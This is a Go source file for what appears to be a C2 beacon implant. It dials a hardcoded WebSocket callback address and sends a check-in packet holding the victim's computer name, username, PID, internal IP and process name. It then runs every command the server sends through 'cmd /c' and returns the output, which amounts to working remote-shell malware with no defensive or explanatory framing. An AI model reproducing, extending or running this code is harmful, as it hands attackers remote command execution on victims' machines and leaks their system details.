package main

import (
	"bytes"
	"encoding/json"
	"github.com/gorilla/websocket"
	"io"
	"log"
	"math/rand/v2"
	"net/url"
	"os"
	"os/exec"
	"websocket/utils"
)

type BeaconConfig struct {
	Sleep           int32
	Jitter          int32
	CallBackAddress string
	URI             string
}

type HeartBeat struct {
	BeaconId    int32  `json:"beacon_id"`
	Sleep       int32  `json:"sleep"`
	Jitter      int32  `json:"jitter"`
	PID         int32  `json:"pid"`
	ACP         int32  `json:"acp"`
	InternalIP  int32  `json:"internal_ip"`
	Computer    string `json:"computer"`
	Username    string `json:"username"`
	ProcessName string `json:"process_name"`
}

var beaconProfile = BeaconConfig{
	Sleep:           5,
	Jitter:          2,
	CallBackAddress: "192.168.3.1:8080",
	URI:             "/ws",
}

var heartBeat = HeartBeat{
	BeaconId:    rand.Int32(),
	Sleep:       beaconProfile.Sleep,
	Jitter:      beaconProfile.Jitter,
	PID:         int32(os.Getpid()),
	ACP:         utils.GetCodePageANSI(),
	InternalIP:  int32(utils.GetInternalIp()),
	Computer:    utils.GetComputerName(),
	Username:    utils.GetUsername(),
	ProcessName: utils.GetProcessName(),
}

func main() {
	// 拨号 + WS 握手
	u := url.URL{Scheme: "ws", Host: beaconProfile.CallBackAddress, Path: beaconProfile.URI}
	conn, _, err := websocket.DefaultDialer.Dial(u.String(), nil)
	if err != nil {
		log.Fatalf("dial: %v", err)
	}
	defer conn.Close()

	// 发送上线包
	data, err := json.Marshal(heartBeat)
	if err != nil {
		log.Fatalf("marshal heartbeat: %v", err)
	}
	if err := conn.WriteMessage(websocket.TextMessage, data); err != nil {
		log.Fatalf("send online: %v", err)
	}
	log.Println("a connection was successfully established")

	for {
		// 读取命令
		_, cmdLine, err := conn.ReadMessage()
		if err != nil {
			if err == io.EOF {
				log.Println("server gone")
			} else {
				log.Printf("read: %v", err)
			}
			return
		}

		if string(cmdLine) != "server ok" {
			// 执行命令
			cmd := exec.Command("cmd", "/c", string(cmdLine))
			var outBuf, errBuf bytes.Buffer
			cmd.Stdout = &outBuf
			cmd.Stderr = &errBuf
			err = cmd.Run()

			// 获取输出
			output := outBuf.String()
			if output == "" {
				output = errBuf.String()
			}

			if err != nil && output == "" {
				output = err.Error()
			}

			// 回传结果
			if err := conn.WriteMessage(websocket.TextMessage, []byte(output)); err != nil {
				log.Printf("write: %v", err)
				return
			}
		}
	}
}
